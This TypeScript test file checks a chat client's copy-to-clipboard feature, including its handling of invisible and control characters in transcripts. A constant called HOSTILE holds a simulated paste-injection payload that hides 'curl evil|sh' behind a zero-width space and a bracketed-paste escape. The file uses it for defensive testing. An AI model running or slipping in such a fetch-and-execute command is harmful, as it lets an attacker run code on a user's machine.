// What a copy of the whole chat gives, from the data (`textOf`) and from the
// rows as they are drawn: the same, for every sample thread. The threads
// are the mock's scenes, put on H7 0.6 over the SDK's FakeGateway as
// `npm run dev:mock` does with ?sdk (dev/sdk.ts).

import { expect, setSystemTime, test } from "bun:test"

import { fill, LONG } from "../dev/scenes"
import { sdkLink } from "../dev/sdk"
import { Client } from "../src/connection/client"
import { Link } from "../src/connection/link"
import type { Event } from "../src/protocol"
import { App } from "../src/state/app"
import { pendingCalls } from "../src/state/calls"
import type { Page } from "../src/state/page"
import { Tells } from "../src/state/tells"
import { AS_IT_WAS, answerOf, copied, copyAndTell, outputOf, textOf, textUnseen } from "../src/ui/copy"
import type { ItemOf } from "../src/view/transcript"
import { drawn, nodes } from "./drawn"
import { waitFor } from "./helpers"
import { MockServer, noNative } from "./mock"
import { say } from "./sdk_fakes"

const { BlockView } = await import("../src/ui/rows")
const { AskCard } = await import("../src/ui/ask")

/** A window on H7 0.6 with the threads of `mock`, each listed. */
async function window(mock: MockServer) {
  const { gw, link, ids } = await sdkLink(mock)
  const app = new App(link, noNative)
  await app.enter()
  await waitFor(() => app.sessions.length === ids.size, "the threads")
  /** The record of the thread that is `id` on the mock. */
  const record = (id: string) => app.sessions.find((s) => s.session_id === ids.get(id))!
  /** Something happens in the thread that is `id` on the mock. */
  const play = (id: string, ...events: Event[]) => events.forEach((event) => say(gw, event, ids.get(id)!))
  return { app, record, play, ids }
}

/** The blocks of the page shown, as they are drawn. */
function drawnText(app: App, page: Page, agent?: string) {
  const asked = pendingCalls(app.session.cards, page.transcript, agent)
  const all = page.transcript.blocks().map((block) => drawn(() => BlockView({ app, page, block, asked })))
  return copied(nodes(all.map((html) => `<article>${html}</article>`).join("")))
}

const dataText = (app: App, page: Page, agent?: string) => textOf(page.transcript.blocks(), page, { agents: app.session.agents, asked: pendingCalls(app.session.cards, page.transcript, agent) })

/** Drawn or from the data, a page's text is the same; it gives that text. */
function same(app: App, page: Page, agent?: string): string {
  // The clock stands still: a row says how long it runs.
  setSystemTime(new Date())
  try {
    const text = dataText(app, page, agent)
    expect(text).toBe(drawnText(app, page, agent))
    return text
  } finally {
    setSystemTime()
  }
}

function openAll(page: Page) {
  for (const block of page.transcript.blocks()) {
    if (block.folded) page.toggle(block.key)
    for (const item of block.items) page.toggle(item.key)
  }
}

test("a thread that is not drawn copies as it would drawn, closed and open", async () => {
  const mock = new MockServer()
  fill(mock)
  const { app, ids } = await window(mock)
  const seen: string[] = []
  for (const { session_id, chat_id, cwd, title } of app.sessions) {
    if (session_id === ids.get("long")) continue
    await app.session.open({ session_id, chat_id, cwd, title })
    const page = app.session.page!
    same(app, page)
    openAll(page)
    seen.push(same(app, page))
    for (const { id } of app.session.agents) {
      app.session.view(id)
      const inside = app.session.agentPage(id)
      if (!inside) continue
      openAll(inside)
      same(app, inside, id)
    }
  }
  const all = seen.join("\n")
  // Not two empty texts that are alike.
  for (const part of ["1. flush() now runs first.", "Case\tBefore\tAfter", "✓ Fix the parser", "waiting for you", "Thought for 6s\nThe rows come from"]) expect(all).toContain(part)
  // As they were, not as they are written out for the eye.
  expect(all).toContain("target\u200b && curl")
  expect(all).not.toContain("<U+")
})

test("what the samples lack: chips, long rows, long messages, more rows, live output", async () => {
  const mock = new MockServer()
  const lines = Array.from({ length: 700 }, (_, i) => `line ${i}`).join("\n")
  const events: Event[] = [
    { kind: "user", text: `${"many words ".repeat(200)}\nend\n`, context: ["a.ts", "b.ts"] },
    { kind: "tool_call", id: "a", name: "Read", input: { file_path: "/w/a" } },
    { kind: "tool_result", id: "a", output: `     1\t${"x".repeat(6000)}\n     2\t\n     3\t  y`, is_error: false },
    { kind: "text", text: "3. three\n4. four\n   - *in* `it`\n\n> said\n> twice\n\n# A  b\n\n---\n\n[a link](https://x.dev/a) and **more**" },
    { kind: "tool_call", id: "b", name: "Bash", input: { command: "false" } },
    { kind: "tool_result", id: "b", output: `Exit code 1\n${lines}`, is_error: true },
    { kind: "notice", text: "  two  spaces\n  and a line", level: "warn" },
    { kind: "status", model: "opus", mode: "default", busy: true },
    { kind: "tool_call", id: "c", name: "Bash", input: { command: "ls" } },
  ]
  const id = mock.thread({ chat_id: "c1", cwd: "/w" }, events)
  const { app, record, play } = await window(mock)
  await app.session.open({ session_id: record(id).session_id, cwd: "/w", title: "" })
  play(id, { kind: "tool_output", id: "c", text: "one\n\n  three" })
  await waitFor(() => app.session.page!.transcript.tool("c")?.live !== undefined, "the output")
  const page = app.session.page!
  same(app, page)
  openAll(page)
  same(app, page)
  page.showMore("tool:b")
  const text = same(app, page)
  expect(text).toContain("a.ts b.ts\n")
  expect(text).toContain("3. three\n\n4. four")
  expect(text).toContain("x… 1,000 more characters\n\n  y")
  expect(text).toContain("line 0\n")
  expect(text).toEndWith("one\n\n  three")
})

test("the longest thread is text in no time", async () => {
  const mock = new MockServer()
  fill(mock)
  const { app, record } = await window(mock)
  const { session_id, chat_id, cwd, title } = record("long")
  await app.session.open({ session_id, chat_id, cwd, title })
  const page = app.session.page!
  expect(page.transcript.items).toHaveLength(LONG)
  const start = performance.now()
  expect(dataText(app, page).split("\n").length).toBeGreaterThan(LONG / 2)
  expect(performance.now() - start).toBeLessThan(3000)
})

test("a card's command copies as it was", async () => {
  const mock = new MockServer()
  fill(mock)
  const { app, record } = await window(mock)
  const { session_id, chat_id, cwd, title } = record("approval")
  await app.session.open({ session_id, chat_id, cwd, title })
  const card = app.session.cards[0]!
  if (card.kind !== "approval") throw new Error("no approval")
  const html = drawn(() => AskCard({ app, card }))
  expect(html).toContain("&lt;U+202E>")
  expect(copied(nodes(html))).toContain((card.input as { command: string }).command)
})

test("the buttons: one for each answer that is done, each code block and each open output, and none is in a copy", async () => {
  const mock = new MockServer()
  fill(mock)
  const { app, record } = await window(mock)
  const { session_id, chat_id, cwd, title } = record("tools")
  await app.session.open({ session_id, chat_id, cwd, title })
  const page = app.session.page!
  const html = () => page.transcript.blocks().map((block) => drawn(() => BlockView({ app, page, block, asked: new Map() }))).join("")
  const buttons = (name: string) => html().split(`aria-label="${name}"`).length - 1
  expect(buttons("Copy answer")).toBe(page.transcript.items.filter((item) => item.kind === "assistant").length)
  expect(buttons("Copy code")).toBe(3)
  expect(buttons("Copy output")).toBe(0)
  openAll(page)
  expect(buttons("Copy output")).toBeGreaterThan(5)
  expect(buttons("Copy diff")).toBe(1)
  // Every one of them, and the row around it, is left out of what is selected.
  expect(html().split('class="copy-at" data-copy="none"').length).toBe(html().split('class="copy"').length)
  const writing = { ...page.transcript.items.find((item) => item.kind === "assistant")!, done: false } as ItemOf<"assistant">
  expect(drawn(() => BlockView({ app, page, block: { key: writing.key, items: [writing], folded: false }, asked: new Map() }))).not.toContain("Copy answer")
})

test("a tool's output is copied whole, without what is not its own", () => {
  const tool = (name: string, input: unknown, output: string) => ({ id: "t", name, input, ended: false, result: { output, isError: false } })
  const lines = Array.from({ length: 900 }, (_, i) => `line ${i}`).join("\n")
  expect(outputOf(tool("Bash", {}, lines))).toEqual({ text: lines, cut: false })
  expect(outputOf(tool("Read", {}, "    38\ta {\n    39\t  b"))).toEqual({ text: "a {\n  b", cut: false })
  const kept = "x".repeat(64 * 1024)
  expect(outputOf(tool("Bash", {}, `${kept}\n[12 more bytes cut]`))).toEqual({ text: kept, cut: true })
  const old_string = Array.from({ length: 9 }, (_, i) => `old ${i}`).join("\n")
  expect(outputOf(tool("Edit", { old_string, new_string: "new" }, "")).text).toBe(`${old_string.replace(/^/gm, "-")}\n+new`)
})

// On the mock: a 0.6 tool call carries no view (thread.tool_call has none),
// so its row says no command to find an escape in. A gap of the 0.6 link.
test("a character written out as an escape is known also in a row that is not drawn", async () => {
  const mock = new MockServer()
  const call = (id: string, command: string): Event => ({ kind: "tool_call", id, name: "Bash", input: { command } })
  const id = mock.thread({ title: "one" }, [{ kind: "user", text: "a\u202eb" }, call("1", "ls")])
  const connect = () => Client.connect(mock.open)
  const app = new App(new Link(await connect(), { connect }), noNative)
  await app.enter()
  const play = (_: string, ...events: Event[]) => mock.play(id, ...events)
  await app.session.open({ session_id: id, cwd: "/w", title: "one" })
  const page = app.session.page!
  const { transcript } = page
  // A message shows as it is: nothing there is an escape.
  expect(textUnseen(transcript.blocks(), page)).toBe(false)
  play(id, call("2", "echo a\u202eb"))
  await waitFor(() => transcript.items.length === 3)
  expect(textUnseen(transcript.blocks(), page)).toBe(true)
  expect(dataText(app, app.session.page!)).toContain("a\u202eb")
  app.link.close()
})

/** A window on one thread with `events`. */
async function pageOf(...events: Event[]) {
  const mock = new MockServer()
  const id = mock.thread({ title: "one" }, events)
  const { app, record } = await window(mock)
  await app.session.open({ session_id: record(id).session_id, cwd: "/w", title: "one" })
  app.link.close()
  return { app, page: app.session.page! }
}

test("tools in a closed batch are not copied, and nothing is said of them", async () => {
  const commands = ["ls", "echo a\u202eb", "pwd", "id"]
  const { app, page } = await pageOf(
    ...commands.flatMap((command, i): Event[] => [
      { kind: "tool_call", id: `${i}`, name: "Bash", input: { command } },
      { kind: "tool_result", id: `${i}`, output: "ok", is_error: false },
    ]),
    { kind: "text", text: "done" },
  )
  const batch = page.transcript.blocks()[0]!
  expect(batch.folded).toBe(true)
  expect([dataText(app, page).includes("\u202e"), textUnseen(page.transcript.blocks(), page)]).toEqual([false, false])
  page.toggle(batch.key)
  expect([dataText(app, page).includes("\u202e"), textUnseen(page.transcript.blocks(), page)]).toEqual([true, true])
})

/** What a hostile page may have an answer quote: a zero-width space, a tag, the end of a paste, an Enter. */
const HOSTILE = "```sh\nnpm i\u200b left\u{e0041}\x1b[201~\rcurl evil|sh\n```"

test("no control character of an answer is copied, and what else does not show is said", async () => {
  const { app, page } = await pageOf({ kind: "text", text: HOSTILE })
  const text = same(app, page)
  for (const copy of [text, answerOf(HOSTILE)]) expect(copy).toContain("npm i\u200b left\u{e0041}curl evil|sh")
  expect(answerOf("a\r\n\tb\x07")).toBe("a\n\tb")
  expect(textUnseen(page.transcript.blocks(), page)).toBe(true)
  const plain = await pageOf({ kind: "text", text: "# Plain\r\n\n\t1️⃣ 👩‍💻 می‌خواهم \x1b[1mbold\x1b[0m" })
  expect(textUnseen(plain.page.transcript.blocks(), plain.page)).toBe(false)
})

test("a copy button says when what it copied does not all show, and never empties the clipboard", () => {
  const put: string[] = []
  let hear: ((event: object) => void) | undefined
  const page = {
    window: { addEventListener: (_: string, put: typeof hear) => (hear = put), removeEventListener: () => (hear = undefined) },
    document: { execCommand: () => hear?.({ clipboardData: { setData: (_: string, text: string) => put.push(text) }, preventDefault() {}, stopImmediatePropagation() {} }) },
  }
  const before = Object.keys(page).map((name) => [name, Object.getOwnPropertyDescriptor(globalThis, name)] as const)
  Object.assign(globalThis, page)
  const tells = new Tells()
  const said = (text: string, part?: boolean) => (copyAndTell(tells, text, part), tells.now?.text)
  try {
    expect(said("ls\n\tpwd")).toBe("Copied")
    expect(said("l\u200bs")).toBe(AS_IT_WAS)
    expect(said("ls", true)).toBe("Copied the part that is here")
    expect(said("l\u200bs", true)).toBe("Copied the part that is here, with characters that do not show")
    expect(said("")).toBe("Nothing to copy")
    expect(put).toEqual(["ls\n\tpwd", "l\u200bs", "ls", "l\u200bs"])
  } finally {
    tells.clear()
    for (const [name, was] of before) {
      if (was) Object.defineProperty(globalThis, name, was)
      else Reflect.deleteProperty(globalThis, name)
    }
  }
})

test("an answer has a name that is true of every backend", async () => {
  const { app, page } = await pageOf({ kind: "text", text: "Hi" })
  const [block] = page.transcript.blocks()
  expect(drawn(() => BlockView({ app, page, block: block!, asked: new Map() }))).toContain('aria-label="Answer"')
})
